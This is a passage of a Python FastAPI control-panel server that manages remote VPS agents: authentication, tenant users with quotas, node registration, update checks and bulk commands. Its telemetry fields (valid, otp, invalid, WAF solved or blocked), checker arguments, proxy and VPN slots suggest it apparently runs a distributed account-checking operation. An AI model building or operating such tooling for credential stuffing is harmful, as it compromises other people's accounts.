        ack_event: asyncio.Event | None = None,
    ) -> dict:
        if cmd_type == "STOP":
            manual_stopped_vids.add(vps_id)
            manual_stopped_at[vps_id] = time.monotonic()
            idle_since.pop(vps_id, None)
        elif cmd_type in ("START", "RESTART"):
            manual_stopped_vids.discard(vps_id)
            manual_stopped_at.pop(vps_id, None)
            idle_since.pop(vps_id, None)
        if cmd_type in ("START", "RESTART"):
            jid_c = str((payload or {}).get("job_id") or "").strip()
            if not jid_c and cmd_type == "RESTART":
                jid_c = str(((await db.get_last_start_payload(vps_id)) or {}).get("job_id") or "").strip()
            if jid_c and _VPS_ID_PAT.match(jid_c) and ".." not in jid_c:
                n_own = await db.get_node_owner(vps_id) or resolved_user
                done_p = os.path.join(_tenant_subdir(n_own, "jobs"), jid_c, "outputs", f"{vps_id}.done")
                with contextlib.suppress(OSError):
                    if os.path.isfile(done_p):
                        os.remove(done_p)
        cmd = await db.enqueue_command(vps_id, cmd_type, payload)
        if ack_event is not None:
            pending_cmd_acks[cmd["cmd_id"]] = (vps_id, ack_event)
        blocked_by_restore = (cmd_type != "RESTORE_OUTPUTS") and (await db.has_unacked_command(vps_id, "RESTORE_OUTPUTS"))
        if not blocked_by_restore and await hub.push_to_agent(vps_id, {"type": "command", "command": cmd}):
            await db.mark_delivered([cmd["cmd_id"]])
        return cmd

    async def _flush_ws_commands(vps_id: str, ws: WebSocket, *, only_pending: bool = False) -> None:
        pending = await db.get_unacked_commands(vps_id)
        delivered_ids: list[str] = []
        for cmd in pending:
            is_restore = str(cmd.get("type") or "").upper() == "RESTORE_OUTPUTS"
            if only_pending and cmd.get("status") != "PENDING":
                if is_restore:
                    break
                continue
            await ws.send_json({"type": "command", "command": cmd})
            delivered_ids.append(cmd["cmd_id"])
            if is_restore:
                break
        if delivered_ids:
            await db.mark_delivered(delivered_ids)

    app.state.push_command_to_node = _push_command_to_node

    @app.get("/api/v1/health")
    async def health():
        wal = await db.wal_mode()
        return {"ok": True, "db": wal.lower(), "agents_online": len(hub.agent_sockets)}

    async def _verify_turnstile(token: str, remote_ip: str) -> bool:
        tok = (token or "").strip()
        if not tok:
            return False
        custom_fn = getattr(app.state, "turnstile_verify_fn", None)
        if custom_fn is not None:
            return bool(await custom_fn(tok, remote_ip))

        def _do() -> bool:
            fields = {"secret": ts_secret, "response": tok}
            if remote_ip:
                fields["remoteip"] = remote_ip
            raw_body = urlencode(fields).encode("utf-8")
            req = urllib.request.Request(
                "https://challenges.cloudflare.com/turnstile/v0/siteverify",
                data=raw_body,
                headers={"Content-Type": "application/x-www-form-urlencoded", "Accept": "application/json"},
                method="POST",
            )
            with urllib.request.urlopen(req, timeout=5.0) as r:
                parsed = json.loads(r.read().decode("utf-8", "replace"))
            return isinstance(parsed, dict) and parsed.get("success") is True

        try:
            return await asyncio.to_thread(_do)
        except Exception as exc:
            LOG.warning("Turnstile verification request failed: %s", exc)
            return False

    @app.get("/api/v1/auth/config")
    async def ui_auth_config():
        return {
            "turnstile_enabled": ts_enabled,
            "turnstile_site_key": ts_site if ts_enabled else "",
        }

    @app.post("/api/v1/auth/login")
    async def ui_login(body: LoginBody, request: Request):
        if not _same_origin_ok(request.headers, request.client.host if request.client else ""):
            raise HTTPException(status_code=403, detail="Cross-origin login denied")
        ip = _client_ip(request)
        uname = body.username.strip()
        ukey = f"u:{uname.lower()}" if uname else ""
        limiter.check(ip)
        if ukey:
            user_limiter.check(ukey)
        if ts_enabled:
            ts_tok = (body.turnstile_token or "").strip()
            if not ts_tok:
                raise HTTPException(status_code=400, detail="Please complete the Cloudflare captcha")
            if not await _verify_turnstile(ts_tok, ip):
                limiter.record_fail(ip)
                raise HTTPException(status_code=403, detail="Cloudflare captcha verification failed")
        user = await db.authenticate_user(uname, body.password)
        if not user:
            limiter.record_fail(ip)
            if ukey:
                user_limiter.record_fail(ukey)
            await asyncio.sleep(0.12)
            raise HTTPException(status_code=401, detail="Invalid username or password")
        limiter.reset(ip)
        if ukey:
            user_limiter.reset(ukey)
        tok = _issue_ui_token(user, _UI_SESSION_TTL)
        csrf = _csrf_for_token(tok)
        resp = JSONResponse(
            {
                "ok": True,
                "token": tok,
                "csrf_token": csrf,
                "username": user["username"],
                "role": user["role"],
                "tier": user["tier"],
                "max_vpn_slots": user["max_vpn_slots"],
                "max_vps": user["max_vps"],
                "own_proxy_count": int(user.get("own_proxy_count") or 0),
                "expires_at": user["expires_at"],
                "expires_in": int(_UI_SESSION_TTL),
            }
        )
        resp.set_cookie(
            key=_UI_SESSION_COOKIE,
            value=tok,
            max_age=int(_UI_SESSION_TTL),
            httponly=True,
            samesite="strict",
            secure=_is_https_request(request.headers, request.url.scheme, request.client.host if request.client else ""),
            path="/",
        )
        return resp

    @app.get("/api/v1/auth/me")
    async def ui_me(
        request: Request,
        user: dict = Depends(require_ui_auth),
        x_ui_token: str | None = Header(default=None, alias="X-UI-Token"),
        authorization: str | None = Header(default=None, alias="Authorization"),
    ):
        tok = x_ui_token or _bearer_token(authorization) or request.cookies.get(_UI_SESSION_COOKIE) or ""
        csrf = _csrf_for_token(tok) if _verify_ui_token(tok) else ""
        return {
            "ok": True,
            "username": user["username"],
            "role": user["role"],
            "tier": user["tier"],
            "max_vpn_slots": user["max_vpn_slots"],
            "max_vps": user["max_vps"],
            "own_proxy_count": int(user.get("own_proxy_count") or 0),
            "expires_at": user["expires_at"],
            "csrf_token": csrf,
        }

    @app.post("/api/v1/auth/logout")
    async def ui_logout(
        request: Request,
        user: dict = Depends(require_ui_auth),
        x_ui_token: str | None = Header(default=None, alias="X-UI-Token"),
        authorization: str | None = Header(default=None, alias="Authorization"),
    ):
        for tok in {x_ui_token, _bearer_token(authorization), request.cookies.get(_UI_SESSION_COOKIE)}:
            info = _verify_ui_token(tok)
            if tok and info is not None:
                now = time.time()
                th = hashlib.sha256(tok.encode("utf-8")).hexdigest()
                exp_ts = min(now + 86400.0, float(info["exp"]))
                for k in [k for k, exp in revoked_ui_tokens.items() if exp <= now]:
                    revoked_ui_tokens.pop(k, None)
                revoked_ui_tokens[th] = exp_ts
                await db.revoke_ui_token(th, exp_ts, is_hash=True)
        await hub.close_user_ui_sockets(user["username"], code=4001)
        resp = JSONResponse({"ok": True})
        resp.delete_cookie(key=_UI_SESSION_COOKIE, path="/")
        return resp

    @app.post("/api/v1/auth/change-password")
    async def ui_change_password(
        body: ChangePasswordBody,
        request: Request,
        user: dict = Depends(require_ui_auth),
    ):
        ip = _client_ip(request)
        uname = str(user["username"])
        ukey = f"u:{uname.lower()}"
        limiter.check(ip)
        user_limiter.check(ukey)
        verified = await db.authenticate_user(uname, body.current_password)
        if verified is None:
            limiter.record_fail(ip)
            user_limiter.record_fail(ukey)
            raise HTTPException(status_code=401, detail="Current password is incorrect")
        limiter.reset(ip)
        user_limiter.reset(ukey)
        try:
            updated = await db.update_user(uname, password=body.new_password)
        except ValueError as ve:
            raise HTTPException(status_code=400, detail=str(ve)) from ve
        if updated is None:
            raise HTTPException(status_code=404, detail="User not found")
        await hub.close_user_ui_sockets(uname, code=4001)
        tok = _issue_ui_token(updated, _UI_SESSION_TTL)
        csrf = _csrf_for_token(tok)
        resp = JSONResponse(
            {
                "ok": True,
                "token": tok,
                "csrf_token": csrf,
                "username": updated["username"],
                "role": updated["role"],
                "tier": updated["tier"],
            }
        )
        resp.set_cookie(
            key=_UI_SESSION_COOKIE,
            value=tok,
            max_age=int(_UI_SESSION_TTL),
            httponly=True,
            samesite="strict",
            secure=_is_https_request(request.headers, request.url.scheme, request.client.host if request.client else ""),
            path="/",
        )
        return resp

    @app.post("/api/v1/ui/ws-ticket")
    async def issue_ws_ticket(request: Request, user: dict = Depends(require_ui_auth)):
        ip = _client_ip(request)
        uname = str(user["username"])
        now = time.monotonic()
        expired = [k for k, rec in ws_tickets.items() if rec[0] <= now]
        for k in expired:
            ws_tickets.pop(k, None)
        user_tickets = [k for k, rec in ws_tickets.items() if rec[2] == uname]
        while len(user_tickets) >= 16:
            ws_tickets.pop(user_tickets.pop(0), None)
        ticket = secrets.token_urlsafe(24)
        ws_tickets[ticket] = (now + 15.0, ip, uname, str(user["role"]))
        return {"ticket": ticket}

    @app.get("/api/v1/users", dependencies=[Depends(require_owner_auth)])
    async def list_users_api():
        return {"users": await db.list_users()}

    @app.post("/api/v1/users", status_code=201, dependencies=[Depends(require_owner_auth)])
    async def create_user_api(body: CreateUserBody):
        exp_ts = float(body.expires_at) if body.expires_at is not None else (
            (time.time() + float(body.expires_days) * 86400.0) if body.expires_days > 0 else 0.0
        )
        try:
            u = await db.create_user(
                body.username,
                body.password,
                tier=body.tier,
                max_vpn_slots=body.max_vpn_slots,
                max_vps=body.max_vps,
                expires_at=exp_ts,
                telegram_chat_id=body.telegram_chat_id,
            )
            return {"ok": True, "user": u}
        except ValueError as ve:
            msg = str(ve)
            raise HTTPException(status_code=409 if "already exists" in msg.lower() else 400, detail=msg) from ve

    @app.patch("/api/v1/users/{username}", dependencies=[Depends(require_owner_auth)])
    async def update_user_api(username: str, body: UpdateUserBody):
        exp_ts = body.expires_at
        if exp_ts is None and body.expires_days is not None:
            exp_ts = (time.time() + float(body.expires_days) * 86400.0) if body.expires_days > 0 else 0.0
        try:
            updated = await db.update_user(
                username,
                password=body.password,
                tier=body.tier,
                max_vpn_slots=body.max_vpn_slots,
                max_vps=body.max_vps,
                status=body.status,
                expires_at=exp_ts,
                telegram_chat_id=body.telegram_chat_id,
            )
        except ValueError as ve:
            raise HTTPException(status_code=400, detail=str(ve)) from ve
        if updated is None:
            raise HTTPException(status_code=404, detail="User not found")
        exp_v = float(updated.get("expires_at") or 0.0)
        is_inactive = str(updated.get("status")) != "active" or (exp_v > 0 and exp_v <= time.time())
        if body.password is not None or is_inactive:
            await hub.close_user_ui_sockets(updated["username"], code=4001)
        if is_inactive:
            unodes, _ = await db.list_nodes(offline_after_s=offline_s, stall_after_s=stall_s, owner_user=updated["username"])
            await hub.close_agent_sockets([str(n.get("vps_id") or "") for n in unodes if n.get("vps_id")], code=4403)
            await _release_broker_leases(owner_user=updated["username"])
        return {"ok": True, "user": updated}

    @app.delete("/api/v1/users/{username}", dependencies=[Depends(require_owner_auth)])
    async def delete_user_api(username: str):
        uname = username.strip()
        try:
            ok = await db.delete_user(uname)
        except ValueError as ve:
            raise HTTPException(status_code=400, detail=str(ve)) from ve
        if not ok:
            raise HTTPException(status_code=404, detail="User not found")
        user_nodes, _ = await db.list_nodes(offline_after_s=offline_s, stall_after_s=stall_s, owner_user=uname)
        for n in user_nodes:
            vid = str(n.get("vps_id") or "")
            if not vid:
                continue
            _invalidate_token_cache(vid)
            live_nodes.pop(vid, None)
            ws_a = hub.agent_sockets.pop(vid, None)
            if ws_a is not None:
                with contextlib.suppress(Exception):
                    await ws_a.close(code=4001)
            for p_rm in (
                os.path.join(base_data, "vpn_pool", f"{vid}.tar.gz"),
                os.path.join(_tenant_subdir(uname, "restore_bundles"), f"{vid}.zip"),
            ):
                with contextlib.suppress(OSError):
                    os.remove(p_rm)
            await db.delete_node(vid)
        await db.purge_user_data(uname)
        if uname and uname != resolved_user:
            with contextlib.suppress(OSError):
                await asyncio.to_thread(shutil.rmtree, os.path.join(base_data, "tenants", uname), True)
        await hub.close_user_ui_sockets(uname, code=4001)
        await _release_broker_leases(owner_user=uname)
        return {"ok": True, "deleted": uname}

    _latest_ver_cache: dict = {"ts": 0.0, "owner": None, "client": None, "client_fail_until": 0.0}
    app.state._latest_ver_cache = _latest_ver_cache
    _latest_ver_lock = asyncio.Lock()

    async def _get_latest_versions(force: bool = False) -> tuple[dict, dict]:
        custom_fn = getattr(app.state, "latest_versions_fn", None)
        if custom_fn is not None:
            res = custom_fn(force)
            if asyncio.iscoroutine(res):
                return await res
            return res
        now_m = time.monotonic()
        if (
            _latest_ver_cache["owner"] is not None
            and _latest_ver_cache["client"] is not None
            and (now_m - float(_latest_ver_cache["ts"])) < (10.0 if force else 60.0)
        ):
            return dict(_latest_ver_cache["owner"]), dict(_latest_ver_cache["client"])

        async with _latest_ver_lock:
            now_m2 = time.monotonic()
            if (
                _latest_ver_cache["owner"] is not None
                and _latest_ver_cache["client"] is not None
                and (now_m2 - float(_latest_ver_cache["ts"])) < (10.0 if force else 60.0)
            ):
                return dict(_latest_ver_cache["owner"]), dict(_latest_ver_cache["client"])

            prev_client = dict(_latest_ver_cache["client"]) if _latest_ver_cache["client"] else {"commit": "", "ts": 0, "subject": "ufas-client"}
            client_repo_url = (os.environ.get("UFASPROXY_CLIENT_REPO_URL") or "https://github.com/lilvoda/ufas-client.git").strip()
            fail_until_cur = float(_latest_ver_cache.get("client_fail_until") or 0.0)
            skip_client_remote = (not force) and (now_m2 < fail_until_cur)

            def _fetch_sync() -> tuple[dict, dict, float]:
                owner_res = {"commit": "", "ts": 0, "subject": ""}
                git_env = {**os.environ, "GIT_TERMINAL_PROMPT": "0"}
                try:
                    rc = subprocess.run(
                        ["git", "-c", f"safe.directory={resolved_repo}", "-C", resolved_repo, "log", "-1", "--abbrev=7", "--format=%h|%ct|%s"],
                        capture_output=True,
                        text=True,
                        encoding="utf-8",
                        errors="replace",
                        env=git_env,
                        timeout=2.0,
                    )
                    if rc.returncode == 0 and "|" in (rc.stdout or ""):
                        h, ts_s, subj = (rc.stdout.strip().split("|", 2) + ["", "", ""])[:3]
                        owner_res = {"commit": h.strip()[:7], "ts": int(ts_s) if ts_s.isdigit() else 0, "subject": subj.strip()[:80]}
                except Exception:
                    pass
                if not owner_res["commit"]:
                    ver_file = os.path.join(resolved_repo, ".ufp_version")
                    try:
                        if os.path.isfile(ver_file):
                            with open(ver_file, "r", encoding="utf-8") as fh:
                                vd = json.load(fh)
                            if isinstance(vd, dict) and str(vd.get("commit") or "").strip():
                                ts_raw = vd.get("ts")
                                ts_val = int(ts_raw) if isinstance(ts_raw, (int, float)) or (isinstance(ts_raw, str) and ts_raw.isdigit()) else 0
                                owner_res = {
                                    "commit": str(vd["commit"]).strip()[:7],
                                    "ts": ts_val,
                                    "subject": str(vd.get("subject") or "").strip()[:80],
                                }
                    except Exception:
                        pass

                client_res = dict(prev_client)
                new_fail_until = fail_until_cur
                if client_repo_url and client_repo_url.lower() not in ("off", "none"):
                    if not skip_client_remote:
                        try:
                            rc2 = subprocess.run(
                                ["git", "ls-remote", client_repo_url, "HEAD"],
                                capture_output=True,
                                text=True,
                                encoding="utf-8",
                                errors="replace",
                                env=git_env,
                                timeout=2.0,
                            )
                            m_sha = re.match(r"^([0-9a-fA-F]{7,40})\s+", (rc2.stdout or "").strip()) if rc2.returncode == 0 else None
                            if m_sha:
                                client_res = {"commit": m_sha.group(1)[:7], "ts": 0, "subject": "ufas-client"}
                                new_fail_until = 0.0
                            else:
                                new_fail_until = time.monotonic() + 300.0
                        except Exception:
                            new_fail_until = time.monotonic() + 300.0
                else:
                    client_res = {"commit": "", "ts": 0, "subject": "ufas-client"}
                    new_fail_until = 0.0
                return owner_res, client_res, new_fail_until

            owner_ver, client_ver, new_fail_until = await asyncio.to_thread(_fetch_sync)
            _latest_ver_cache["ts"] = time.monotonic()
            _latest_ver_cache["owner"] = owner_ver
            _latest_ver_cache["client"] = client_ver
            _latest_ver_cache["client_fail_until"] = new_fail_until
            return dict(owner_ver), dict(client_ver)

    async def _list_nodes_live(self_db=None, owner_user: str | None = None) -> tuple[list[dict], dict]:
        nodes, summary = await db.list_nodes(offline_after_s=offline_s, stall_after_s=stall_s, owner_user=owner_user)
        if not live_nodes:
            return nodes, summary
        now = time.time()
        online = 0
        running = 0
        agg = {k: 0 for k in ("checked", "total", "valid", "otp", "invalid", "error", "waf", "waf_solved", "waf_blocked", "workers_live", "workers_total")}
        rate_sum = 0.0
        for n in nodes:
            vid = n["vps_id"]
            ln = live_nodes.get(vid)
            if ln:
                db_seen = float(n.get("last_seen") or 0.0)
                ln_seen = float(ln.get("last_seen") or 0.0)
                if ln_seen > db_seen:
                    n["last_seen"] = ln_seen
                    n["last_seen_ago_s"] = round(max(0.0, now - ln_seen), 1)
                if ln.get("telemetry") is not None:
                    # live_nodes always holds fresher telemetry than DB's 20s flush; ping/hits only advance last_seen.
                    n["telemetry"] = ln["telemetry"]
                    if ln.get("os_info"):
                        n["os_info"] = ln["os_info"]
                if ln.get("state") and ln_seen >= db_seen - 0.05:
                    n["state"] = str(ln["state"]).upper()
                last_tel = float(ln.get("last_telemetry_at") or 0.0)
                last_seen = float(n.get("last_seen") or 0.0)
                raw_st = str(n.get("state") or "OFFLINE").upper()
                if last_seen <= 0 or (now - last_seen) > offline_s:
                    n["effective_state"] = "OFFLINE"
                elif raw_st in ("RUNNING", "ROTATING", "STARTING") and last_tel > 0 and (now - last_tel) > stall_s:
                    n["effective_state"] = "STALLED"
                else:
                    n["effective_state"] = raw_st
            eff_st = n["effective_state"]
            if eff_st != "OFFLINE":
                online += 1
                prog = (n.get("telemetry") or {}).get("progress") or {}
                for k in agg:
                    agg[k] += int(prog.get(k) or 0)
                if eff_st in ("RUNNING", "ROTATING"):
                    rate_sum += effective_telemetry_rate(n.get("telemetry"))
            if eff_st in ("RUNNING", "ROTATING", "STARTING"):
                running += 1
            tel_jid = str((n.get("telemetry") or {}).get("job_id") or n.get("job_id") or "")
            if tel_jid:
                if tel_jid not in job_start_cache:
                    jrow = await db.get_job(tel_jid)
                    if len(job_start_cache) >= 512:
                        job_start_cache.clear()
                    job_start_cache[tel_jid] = float(jrow["created_at"]) if (jrow and jrow.get("created_at")) else 0.0
                if job_start_cache[tel_jid] > 0:
                    n["job_created_at"] = job_start_cache[tel_jid]
        summary = {
            "total_nodes": len(nodes),
            "online_nodes": online,
            "running_nodes": running,
            **agg,
            "rate_per_sec": round(rate_sum, 2),
            "cpm": round(rate_sum * 60),
        }
        return nodes, summary

    async def _assert_vps_access(user: dict, vps_ids: list[str]) -> list[dict]:
        clean_ids = list(dict.fromkeys(_validate_safe_id(v, "vps_id") for v in vps_ids))
        if not clean_ids:
            return []
        nodes, _ = await _list_nodes_live()
        by_id = {n["vps_id"]: n for n in nodes}
        unknown = [v for v in clean_ids if v not in by_id]
        if unknown:
            raise HTTPException(status_code=404, detail=f"Unknown VPS IDs: {', '.join(unknown)}")
        if not _is_owner(user):
            uname = _tenant_of(user)
            forbidden = [v for v in clean_ids if str(by_id[v].get("owner_user") or resolved_user) != uname]
            if forbidden:
                raise HTTPException(status_code=403, detail=f"Forbidden VPS IDs: {', '.join(forbidden)}")
        return [by_id[v] for v in clean_ids]

    async def _build_snapshot(*, strip_unchanged_inputs: bool = False, owner_user: str | None = None) -> dict:
        nodes, summary = await _list_nodes_live(owner_user=owner_user)
        if strip_unchanged_inputs and nodes:
            last_inputs: dict = bcast_state["last_inputs"]  # type: ignore[assignment]
            trimmed: list[dict] = []
            for n in nodes:
                vid = n["vps_id"]
                tel = n.get("telemetry") or {}
                li = tel.get("local_inputs")
                if isinstance(li, list):
                    sig = tuple((str(x.get("path") or ""), int(x.get("size") or 0), int(x.get("mtime") or 0)) for x in li if isinstance(x, dict))
                    if last_inputs.get(vid) == sig:
                        tel_c = dict(tel)
                        tel_c.pop("local_inputs", None)
                        n_c = dict(n)
                        n_c["telemetry"] = tel_c
                        trimmed.append(n_c)
                        continue
                    last_inputs[vid] = sig
                trimmed.append(n)
            nodes = trimmed
        owner_ver, client_ver = await _get_latest_versions()
        if owner_user is not None and owner_user != resolved_user:
            return {"type": "snapshot", "nodes": nodes, "summary": summary, "latest_version": client_ver}
        return {
            "type": "snapshot",
            "nodes": nodes,
            "summary": summary,
            "latest_version": owner_ver,
            "latest_client_version": client_ver,
        }

    async def _broadcast_snapshot(*, strip_unchanged_inputs: bool = False) -> None:
        if app_closing[0] or not hub.ui_sockets:
            return
        bcast_state["last_t"] = time.monotonic()
        scopes: dict[str | None, list[WebSocket]] = defaultdict(list)
        for ws in list(hub.ui_sockets):
            meta = hub.ui_socket_meta.get(ws) or {}
            scope = None if str(meta.get("role") or "") == "owner" else (str(meta.get("username") or "__none__"))
            scopes[scope].append(ws)
        for scope, ws_list in scopes.items():
            snap = await _build_snapshot(strip_unchanged_inputs=strip_unchanged_inputs, owner_user=scope)
            dead: list[WebSocket] = []
            for ws in ws_list:
                try:
                    await asyncio.wait_for(ws.send_json(snap), timeout=3.0)
                except Exception:
                    dead.append(ws)
            for ws in dead:
                hub.ui_sockets.discard(ws)
                hub.ui_socket_meta.pop(ws, None)

    def _schedule_snapshot_broadcast() -> None:
        if not hub.ui_sockets:
            return
        now_m = time.monotonic()
        elapsed = now_m - float(bcast_state.get("last_t") or 0.0)
        pending_t = bcast_state.get("timer")
        if pending_t is not None and not pending_t.done():
            return

        async def _emit_later(delay: float) -> None:
            try:
                if delay > 0:
                    await asyncio.sleep(delay)
                if hub.ui_sockets:
                    await _broadcast_snapshot(strip_unchanged_inputs=True)
            except asyncio.CancelledError:
                pass
            finally:
                bcast_state["timer"] = None

        delay = 0.0 if elapsed >= 0.9 else max(0.05, 0.9 - elapsed)
        bcast_state["timer"] = asyncio.create_task(_emit_later(delay))

    @app.get("/api/v1/vps")
    async def list_vps(user: dict = Depends(require_ui_auth)):
        snap = await _build_snapshot(strip_unchanged_inputs=False, owner_user=_list_scope_owner(user))
        out = {"nodes": snap["nodes"], "summary": snap["summary"], "latest_version": snap["latest_version"]}
        if "latest_client_version" in snap:
            out["latest_client_version"] = snap["latest_client_version"]
        return out

    @app.post("/api/v1/updates/check")
    async def check_agent_updates(user: dict = Depends(require_ui_auth)):
        owner_ver, client_ver = await _get_latest_versions(force=True)
        if not _is_owner(user):
            return {"ok": True, "latest_version": client_ver}
        return {"ok": True, "latest_version": owner_ver, "latest_client_version": client_ver}

    async def _validate_target_owner_for_vps(owner_raw: str) -> tuple[str, dict | None, int | None]:
        target_owner = (owner_raw or "").strip() or resolved_user
        if target_owner == resolved_user:
            return target_owner, None, None
        t_rec = await db.get_user(target_owner)
        if t_rec is None:
            raise HTTPException(status_code=404, detail=f"Owner user not found: {target_owner!r}")
        if str(t_rec.get("role") or "") == "owner":
            return target_owner, t_rec, None
        exp = float(t_rec.get("expires_at") or 0.0)
        if str(t_rec.get("status") or "") != "active" or (exp > 0 and exp <= time.time()):
            raise HTTPException(status_code=403, detail=f"Target user {target_owner!r} is suspended or expired")
        return target_owner, t_rec, int(t_rec.get("max_vps") or 0)

    def _resolve_client_induk_url(explicit_url: str, request: Request, fallback_gw: str = "") -> str:
        induk_url = (explicit_url or resolved_public_url or str(request.base_url)).rstrip("/")
        if not explicit_url and not resolved_public_url and fallback_gw:
            import urllib.parse as _up
            ipr = _up.urlsplit(induk_url)
            gpr = _up.urlsplit(fallback_gw)
            if ipr.hostname in ("127.0.0.1", "localhost", "::1") and gpr.hostname and gpr.hostname not in ("127.0.0.1", "localhost", "::1"):
                port_s = f":{ipr.port}" if ipr.port else ""
                induk_url = f"{ipr.scheme}://{gpr.hostname}{port_s}"
        return induk_url

    @app.post("/api/v1/vps", status_code=201, dependencies=[Depends(require_owner_auth)])
    async def register_vps(body: RegisterNodeBody):
        vid = _validate_safe_id(body.vps_id, "vps_id")
        target_owner, target_user_rec, target_max_vps = await _validate_target_owner_for_vps(body.owner_user)
        existing_owner = await db.get_node_owner(vid)
        if existing_owner is not None and existing_owner != target_owner:
            raise HTTPException(status_code=409, detail=f"VPS ID {vid!r} is already owned by another user")
        if existing_owner is None and target_max_vps is not None:
            cur_vps = await db.count_nodes(target_owner)
            if cur_vps >= target_max_vps:
                raise HTTPException(status_code=403, detail=f"VPS quota exceeded ({cur_vps}/{target_max_vps})")
        raw_token = secrets.token_urlsafe(32)
        is_vip_owner = bool(target_owner != resolved_user and (not target_user_rec or str(target_user_rec.get("role") or "") != "owner"))
        eff_def_workers = 4 if is_vip_owner else body.default_workers
        try:
            node = await db.register_node(
                vid,
                body.name.strip() or vid,
                eff_def_workers,
                raw_token,
                os_info=body.os_info,
                owner_user=target_owner,
                max_vps=target_max_vps,
            )
        except ValueError as ve:
            msg = str(ve)
            raise HTTPException(status_code=(403 if "quota exceeded" in msg.lower() else 409), detail=msg) from ve
        old_ws = hub.agent_sockets.pop(vid, None)
        if old_ws is not None:
            with contextlib.suppress(Exception):
                await asyncio.wait_for(old_ws.close(code=4001), timeout=1.5)
        _invalidate_token_cache(vid)
        live_nodes.pop(vid, None)
        await _broadcast_snapshot()
        return {**node, "agent_token": raw_token}

    @app.post("/api/v1/vps/{vps_id}/rotate-token", dependencies=[Depends(require_owner_auth)])
    async def rotate_token(vps_id: str):
        vid = _validate_safe_id(vps_id, "vps_id")
        raw_token = secrets.token_urlsafe(32)
        if not await db.rotate_node_token(vid, raw_token):
            raise HTTPException(status_code=404, detail="VPS not found")
        _invalidate_token_cache(vid)
        old_ws = hub.agent_sockets.pop(vid, None)
        if old_ws is not None:
            with contextlib.suppress(Exception):
                await asyncio.wait_for(old_ws.close(code=4001), timeout=1.5)
        return {"vps_id": vid, "agent_token": raw_token}

    @app.delete("/api/v1/vps/{vps_id}", dependencies=[Depends(require_owner_auth)])
    async def remove_vps(vps_id: str):
        vid = _validate_safe_id(vps_id, "vps_id")
        if (prov_jobs.get(vid) or {}).get("status") == "running":
            raise HTTPException(status_code=409, detail=f"Provision/replace currently running for {vid}")
        node_owner = await db.get_node_owner(vid) or resolved_user
        _invalidate_token_cache(vid)
        live_nodes.pop(vid, None)
        state_backup_ts.pop(vid, None)
        idle_since.pop(vid, None)
        manual_stopped_vids.discard(vid)
        manual_stopped_at.pop(vid, None)
        auto_idle_cooldown.pop(vid, None)
        bcast_state["last_inputs"].pop(vid, None)  # type: ignore[union-attr]
        old_ws = hub.agent_sockets.pop(vid, None)
        if old_ws is not None:
            with contextlib.suppress(Exception):
                await asyncio.wait_for(old_ws.close(code=4001), timeout=1.5)
        await _release_broker_leases(vps_id=vid)
        if not await db.delete_node(vid):
            raise HTTPException(status_code=404, detail="VPS not found")
        for p_rm in (
            os.path.join(_tenant_subdir(node_owner, "vps_outputs"), f"{vid}.zip"),
            os.path.join(base_data, "vpn_pool", f"{vid}.tar.gz"),
            os.path.join(_tenant_subdir(node_owner, "restore_bundles"), f"{vid}.zip"),
        ):
            with contextlib.suppress(OSError):
                os.remove(p_rm)
        if node_owner == resolved_user:
            with contextlib.suppress(OSError):
                os.remove(os.path.join(base_data, "restore_bundles", f"{vid}.zip"))
        await _broadcast_snapshot()
        return {"deleted": vid}

    def _extract_workers_from_args(args: list[str] | None) -> int | None:
        if not args:
            return None
        found: int | None = None
        i = 0
        while i < len(args):
            a = str(args[i]).strip()
            val = ""
            if a in ("--workers", "-w") and i + 1 < len(args):
                val = str(args[i + 1]).strip()
                i += 2
            elif a.startswith(("--workers=", "-w=")):
                val = a.split("=", 1)[1].strip()
                i += 1
            else:
                i += 1
                continue
            if val.isdigit():
                iv = int(val)
                found = iv if found is None else max(found, iv)
        return found

    @app.post("/api/v1/commands/bulk")
    async def bulk_commands(body: BulkCommandBody, user: dict = Depends(require_ui_auth)):
        ctype = body.type.strip().upper()
        if ctype not in _ALLOWED_COMMANDS:
            raise HTTPException(status_code=400, detail=f"Unknown command type: {ctype}")
        if ctype in ("SET_INDUK", "SYNC_VPN", "PUT_FILE", "DELETE_FILE", "RENAME_FILE", "RESTORE_OUTPUTS") and not _is_owner(user):
            raise HTTPException(status_code=403, detail="Owner access required for this command")
        payload = dict(body.payload or {})
        if isinstance(payload.get("args"), list):
            payload["args"] = _validate_checker_args([str(x) for x in payload["args"]])
        if ctype == "SET_INDUK":
            for k in ("new_induk_url", "new_ufasproxy_url"):
                u = str(payload.get(k) or "").strip()
                if u and (any(ch.isspace() or ord(ch) < 32 for ch in u) or not u.startswith(("http://", "https://"))):
                    raise HTTPException(status_code=400, detail=f"Invalid {k}")
        if ctype == "START":
            if payload.get("job_id"):
                _validate_safe_id(str(payload["job_id"]), "job_id")
            is_vip_bulk = not _is_owner(user)
            vip_byop = False
            if is_vip_bulk:
                vp_cfg_b = await db.get_user_proxy_cfg(_tenant_of(user))
                vip_byop = bool(vp_cfg_b.get("proxies"))
            b_args = [str(x) for x in (payload.get("args") or [])] if isinstance(payload.get("args"), list) else []
            has_w_b = any(a in ("--workers", "-w") or a.startswith(("--workers=", "-w=")) for a in b_args)
            w_p = payload.get("workers")
            eff_w = 0
            if w_p is not None and str(w_p).strip().lower() not in ("", "0", "auto"):
                if not str(w_p).isdigit() or not (1 <= int(w_p) <= 30):
                    raise HTTPException(status_code=400, detail="workers must be 1..30 or auto")
                eff_w = int(w_p)
            elif is_vip_bulk and not has_w_b:
                def_w_b = 8 if vip_byop else 4
                payload["workers"] = def_w_b
                eff_w = def_w_b
            if is_vip_bulk:
                if not any(a == "--tabs" or a.startswith("--tabs=") for a in b_args):
                    b_args.extend(["--tabs", "1" if vip_byop else "2"])
                if not any(a == "--browsers" or a.startswith("--browsers=") for a in b_args):
                    b_args.extend(["--browsers", "8" if vip_byop else "4"])
                payload["args"] = b_args
            arg_w = _extract_workers_from_args(b_args or None)
            if arg_w is not None:
                eff_w = max(eff_w, arg_w)
            if is_vip_bulk:
                if vip_byop:
                    max_vps_b = int(user.get("max_vps") or 0)
                    uniq_vids = list(dict.fromkeys(body.vps_ids))
                    if len(uniq_vids) > max_vps_b:
                        raise HTTPException(
                            status_code=403,
                            detail=f"Requested VPS ({len(uniq_vids)}) exceed VPS quota ({max_vps_b})",
                        )
                    if eff_w > 16:
                        raise HTTPException(
                            status_code=403,
                            detail=f"BYOP per-VPS workers ({eff_w}) exceed max 16",
                        )
                elif eff_w > 0:
                    max_vpn_slots = int(user.get("max_vpn_slots") or 0)
                    req_w = eff_w * max(1, len(body.vps_ids))
                    if req_w > max_vpn_slots:
                        raise HTTPException(
                            status_code=403,
